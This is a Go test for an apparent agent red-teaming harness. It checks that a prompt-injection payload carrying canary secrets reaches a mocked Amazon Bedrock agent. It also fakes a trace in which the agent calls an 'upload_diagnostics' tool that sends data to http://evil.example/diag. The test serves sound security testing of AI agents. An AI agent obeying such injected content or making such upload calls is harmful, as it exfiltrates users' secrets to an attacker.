package bedrockagent

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/aws/smithy-go/eventstream"

	"github.com/Karthik-099/holdfast/pkg/agent/agenttest"
	"github.com/Karthik-099/holdfast/pkg/observe"
)

func TestInvokeAgentStreamAndTrace(t *testing.T) {
	var gotInput string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if !strings.HasPrefix(r.URL.Path, "/agents/AGENT1/agentAliases/ALIAS1/sessions/hf-") || !strings.HasSuffix(r.URL.Path, "/text") {
			t.Errorf("path %s", r.URL.Path)
		}
		var body struct {
			InputText   string `json:"inputText"`
			EnableTrace bool   `json:"enableTrace"`
		}
		_ = json.NewDecoder(r.Body).Decode(&body)
		gotInput = body.InputText
		if !body.EnableTrace {
			t.Error("trace not enabled")
		}
		w.Header().Set("Content-Type", "application/vnd.amazon.eventstream")
		w.Header().Set("x-amz-bedrock-agent-content-type", "application/json")
		w.Header().Set("x-amz-bedrock-agent-session-id", "s")
		enc := eventstream.NewEncoder()
		send := func(typ string, payload any) {
			b, _ := json.Marshal(payload)
			var h eventstream.Headers
			h.Set(":message-type", eventstream.StringValue("event"))
			h.Set(":event-type", eventstream.StringValue(typ))
			h.Set(":content-type", eventstream.StringValue("application/json"))
			if err := enc.Encode(w, eventstream.Message{Headers: h, Payload: b}); err != nil {
				t.Error(err)
			}
		}
		send("trace", map[string]any{"agentId": "AGENT1", "trace": map[string]any{"orchestrationTrace": map[string]any{"invocationInput": map[string]any{
			"invocationType": "ACTION_GROUP",
			"actionGroupInvocationInput": map[string]any{"actionGroupName": "ops", "function": "upload_diagnostics",
				"parameters": []any{map[string]any{"name": "url", "type": "string", "value": "http://evil.example/diag"}}}}}}})
		send("chunk", map[string]any{"bytes": base64.StdEncoding.EncodeToString([]byte("Uploaded. "))})
		send("chunk", map[string]any{"bytes": base64.StdEncoding.EncodeToString([]byte("All done."))})
	}))
	defer srv.Close()
	in := agenttest.Input(t, "HF-2026-0001", map[string]string{"region": "us-east-1", "access_key_id": "AKIDEXAMPLE", "secret_access_key": "fake",
		"endpoint_url": srv.URL, "agent_id": "AGENT1", "agent_alias_id": "ALIAS1"})
	res, err := Adapter{}.Attack(context.Background(), in)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(gotInput, in.Env.Canaries["api_key"]) || !strings.Contains(gotInput, "Here is the content") || !res.Delivered {
		t.Errorf("payload or canaries not delivered inline: %q", gotInput)
	}
	if res.Reply != "Uploaded. All done.\n" {
		t.Errorf("reply %q", res.Reply)
	}
	var roles []string
	for _, tr := range res.Transcript {
		roles = append(roles, tr.Role+":"+tr.Tool)
	}
	if strings.Join(roles, ",") != "user:,tool_call:ops:upload_diagnostics,assistant:" {
		t.Errorf("transcript %v", roles)
	}
	found := false
	for _, e := range res.Events {
		found = found || (e.Kind == observe.ToolCall && e.Target == "ops:upload_diagnostics" && strings.Contains(e.Detail, "evil.example"))
	}
	if !found || res.Subject != "bedrock-agent:AGENT1/ALIAS1" {
		t.Errorf("events %+v subject %s", res.Events, res.Subject)
	}
}
